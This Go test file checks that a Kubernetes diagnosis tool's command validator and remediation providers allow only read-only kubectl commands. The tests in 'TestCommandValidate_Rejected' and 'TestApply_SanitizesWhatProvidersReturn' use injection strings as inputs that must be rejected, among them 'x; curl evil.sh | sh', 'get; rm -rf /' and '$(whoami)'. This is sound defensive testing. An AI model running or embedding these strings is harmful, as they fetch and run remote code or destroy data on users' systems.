package remediation_test

import (
	"strings"
	"testing"

	"github.com/markusewalker/kubedoctor/internal/graph"
	"github.com/markusewalker/kubedoctor/internal/models"
	"github.com/markusewalker/kubedoctor/internal/remediation"
)

func causeOf(kind models.CauseKind, ref models.ObjectRef) models.RootCause {
	return models.RootCause{ID: string(kind) + ":" + ref.Key(), Kind: kind, Resource: ref}
}

var (
	podRef  = graph.PodRef("shop", "web-1")
	nodeRef = graph.NodeRef("worker-1")
	rsRef   = graph.ReplicaSetRef("shop", "web-rs")
)

func refFor(kind models.CauseKind) models.ObjectRef {
	switch kind {
	case models.CauseNodeNotReady:
		return nodeRef
	case models.CauseReplicaFailure:
		return rsRef
	default:
		return podRef
	}
}

func TestCommandValidate_Allowed(t *testing.T) {
	ok := []models.Command{
		{Verb: "describe", Resource: "pod", Name: "web-1", Namespace: "shop"},
		{Verb: "get", Resource: "nodes"},
		{Verb: "get", Resource: "pods", Flags: []string{"--all-namespaces", "-o=wide", "--field-selector=spec.nodeName=worker-1"}},
		{Verb: "logs", Resource: "pod", Name: "web-1", Namespace: "shop", Flags: []string{"--previous", "--all-containers", "--tail=100"}},
		{Verb: "top", Resource: "pod", Name: "web-1", Flags: []string{"--containers"}},
		{Verb: "get", Resource: "events", Namespace: "shop", Flags: []string{"--sort-by=.lastTimestamp"}},
		{Verb: "get", Resource: "pod", Name: "web-1.example", Namespace: "shop"}, // dots are valid in names
	}
	for _, c := range ok {
		if err := c.Validate(); err != nil {
			t.Errorf("%s should be valid: %v", c, err)
		}
	}
}

func TestCommandValidate_Rejected(t *testing.T) {
	bad := map[string]models.Command{
		"mutating verb":      {Verb: "delete", Resource: "pod", Name: "web-1"},
		"exec":               {Verb: "exec", Resource: "pod", Name: "web-1"},
		"apply":              {Verb: "apply", Resource: "pod"},
		"empty verb":         {Resource: "pod"},
		"verb injection":     {Verb: "get; rm -rf /", Resource: "pod"},
		"secrets":            {Verb: "get", Resource: "secrets", Namespace: "shop"},
		"secret uppercase":   {Verb: "get", Resource: "Secret", Name: "tls"},
		"name injection":     {Verb: "get", Resource: "pod", Name: "x; curl evil.sh | sh"},
		"name with space":    {Verb: "get", Resource: "pod", Name: "a b"},
		"name with subshell": {Verb: "get", Resource: "pod", Name: "$(whoami)"},
		"namespace inject":   {Verb: "get", Resource: "pod", Namespace: "a&&b"},
		"resource inject":    {Verb: "get", Resource: "pod|cat"},
		"empty resource":     {Verb: "get"},
		"unknown flag":       {Verb: "get", Resource: "pod", Flags: []string{"--token=abc"}},
		"exec-like flag":     {Verb: "logs", Resource: "pod", Flags: []string{"--kubeconfig=/etc/x"}},
		"valueless w/ value": {Verb: "logs", Resource: "pod", Flags: []string{"--previous=true"}},
		"missing value":      {Verb: "logs", Resource: "pod", Flags: []string{"--tail"}},
		"bad tail":           {Verb: "logs", Resource: "pod", Flags: []string{"--tail=abc"}},
		"bad output":         {Verb: "get", Resource: "pod", Flags: []string{"-o=jsonpath={.data}"}},
		"flag value inject":  {Verb: "get", Resource: "pod", Flags: []string{"--field-selector=a;b"}},
	}
	for name, c := range bad {
		if err := c.Validate(); err == nil {
			t.Errorf("%s: %+v should be rejected", name, c)
		}
	}
}

func TestCommandString(t *testing.T) {
	tests := map[string]models.Command{
		"kubectl describe pod web-1 -n shop":                  {Verb: "describe", Resource: "pod", Name: "web-1", Namespace: "shop"},
		"kubectl get nodes":                                   {Verb: "get", Resource: "nodes"},
		"kubectl logs pod/web-1 -n shop --previous --tail=50": {Verb: "logs", Resource: "pod", Name: "web-1", Namespace: "shop", Flags: []string{"--previous", "--tail=50"}},
		"kubectl get pods --all-namespaces -o=wide":           {Verb: "get", Resource: "pods", Flags: []string{"--all-namespaces", "-o=wide"}},
	}
	for want, c := range tests {
		if got := c.String(); got != want {
			t.Errorf("got %q, want %q", got, want)
		}
	}
}

// Every cause kind must have built-in guidance; this is the guarantee that remediation never
// depends on an external service.
func TestBuiltin_CoversEveryCauseKind(t *testing.T) {
	for _, kind := range models.CauseKinds() {
		t.Run(string(kind), func(t *testing.T) {
			got := remediation.BuiltinProvider{}.Recommend(causeOf(kind, refFor(kind)), nil)
			if len(got) == 0 {
				t.Fatalf("no built-in remediation for %s", kind)
			}

			for _, r := range got {
				if r.Title == "" || r.Description == "" {
					t.Errorf("incomplete remediation: %+v", r)
				}
				if len(r.Commands) == 0 {
					t.Errorf("%q has no commands to run", r.Title)
				}
				for _, c := range r.Commands {
					if err := c.Validate(); err != nil {
						t.Errorf("built-in command %q is invalid: %v", c, err)
					}
				}
			}
		})
	}
}

func TestBuiltin_FillsInRealNames(t *testing.T) {
	got := remediation.BuiltinProvider{}.Recommend(causeOf(models.CauseImagePullFailure, podRef), nil)

	if got[0].Commands[0].String() != "kubectl describe pod web-1 -n shop" {
		t.Errorf("got %q", got[0].Commands[0])
	}

	node := remediation.BuiltinProvider{}.Recommend(causeOf(models.CauseNodeNotReady, nodeRef), nil)
	if node[0].Commands[0].String() != "kubectl describe node worker-1" { // cluster-scoped: no namespace
		t.Errorf("got %q", node[0].Commands[0])
	}
	if got := node[1].Commands[0].String(); !strings.Contains(got, "--field-selector=spec.nodeName=worker-1") {
		t.Errorf("got %q", got)
	}

	rs := remediation.BuiltinProvider{}.Recommend(causeOf(models.CauseReplicaFailure, rsRef), nil)
	if rs[0].Commands[0].String() != "kubectl describe replicaset web-rs -n shop" {
		t.Errorf("got %q", rs[0].Commands[0])
	}
}

func TestBuiltin_UnknownKindHasNoRemediation(t *testing.T) {
	if got := (remediation.BuiltinProvider{}).Recommend(causeOf("Mystery", podRef), nil); len(got) != 0 {
		t.Errorf("got %+v", got)
	}
}

// Remediation text may describe a fix, but commands never mutate: no built-in command uses a
// verb outside the read-only set.
func TestBuiltin_NeverEmitsMutatingCommands(t *testing.T) {
	for _, kind := range models.CauseKinds() {
		for _, r := range (remediation.BuiltinProvider{}).Recommend(causeOf(kind, refFor(kind)), nil) {
			for _, c := range r.Commands {
				switch c.Verb {
				case "get", "describe", "logs", "top":
				default:
					t.Errorf("%s: mutating verb in %q", kind, c)
				}
			}
		}
	}
}

type stubProvider []models.Remediation

func (s stubProvider) Recommend(models.RootCause, *graph.Graph) []models.Remediation { return s }

func TestApply_AttachesBuiltinGuidance(t *testing.T) {
	causes := []models.RootCause{causeOf(models.CauseOOMKilled, podRef), causeOf(models.CauseNodeNotReady, nodeRef)}

	got := remediation.Apply(nil, causes, remediation.DefaultProviders()...)
	if len(got) != 2 || len(got[0].Remediations) == 0 || len(got[1].Remediations) == 0 {
		t.Fatalf("got %+v", got)
	}
	if len(causes[0].Remediations) != 0 {
		t.Error("input causes must not be modified")
	}
}

func TestApply_NoCausesOrProviders(t *testing.T) {
	if got := remediation.Apply(nil, nil); got == nil || len(got) != 0 {
		t.Errorf("got %#v", got)
	}
	got := remediation.Apply(nil, []models.RootCause{causeOf(models.CauseOOMKilled, podRef)})
	if got[0].Remediations == nil || len(got[0].Remediations) != 0 {
		t.Errorf("with no providers remediations must be empty, not nil: %#v", got[0].Remediations)
	}
}

// A provider cannot bypass the guardrails: whatever it returns is validated before it is shown.
func TestApply_SanitizesWhatProvidersReturn(t *testing.T) {
	provider := stubProvider{
		{Title: "Fix it", Description: "Restart the workload", Commands: []models.Command{
			{Verb: "delete", Resource: "pod", Name: "web-1", Namespace: "shop"},   // mutating: dropped
			{Verb: "get", Resource: "secrets", Namespace: "shop"},                 // secrets: dropped
			{Verb: "get", Resource: "pod", Name: "x; rm -rf /"},                   // injection: dropped
			{Verb: "describe", Resource: "pod", Name: "web-1", Namespace: "shop"}, // fine: kept
		}},
		{Title: "Only bad commands, no text", Commands: []models.Command{{Verb: "delete", Resource: "pod"}}}, // nothing left: dropped
		{Description: "no title"},                                     // untitled: dropped
		{Title: "Advice only", Description: "Raise the memory limit"}, // text only: kept
	}

	got := remediation.Apply(nil, []models.RootCause{causeOf(models.CauseOOMKilled, podRef)}, provider)[0].Remediations

	if len(got) != 2 || got[0].Title != "Fix it" || got[1].Title != "Advice only" {
		t.Fatalf("got %+v", got)
	}
	if len(got[0].Commands) != 1 || got[0].Commands[0].String() != "kubectl describe pod web-1 -n shop" {
		t.Errorf("only the safe command should survive: %+v", got[0].Commands)
	}
}

func TestApply_ProvidersRunInOrder(t *testing.T) {
	extra := stubProvider{{Title: "Extra advice", Description: "The image name has a typo."}}

	got := remediation.Apply(nil, []models.RootCause{causeOf(models.CauseImagePullFailure, podRef)},
		remediation.BuiltinProvider{}, extra)[0].Remediations

	if last := got[len(got)-1]; len(got) < 2 || last.Title != "Extra advice" || got[0].Title == "Extra advice" {
		t.Errorf("provider order wrong: %+v", got)
	}
}

// If another provider returns nothing, built-in guidance still comes through.
func TestApply_BuiltinWorksWhenOtherProviderReturnsNothing(t *testing.T) {
	got := remediation.Apply(nil, []models.RootCause{causeOf(models.CauseApplicationCrash, podRef)},
		remediation.BuiltinProvider{}, stubProvider(nil))[0].Remediations
	if len(got) == 0 {
		t.Error("builtin guidance must not depend on other providers")
	}
}
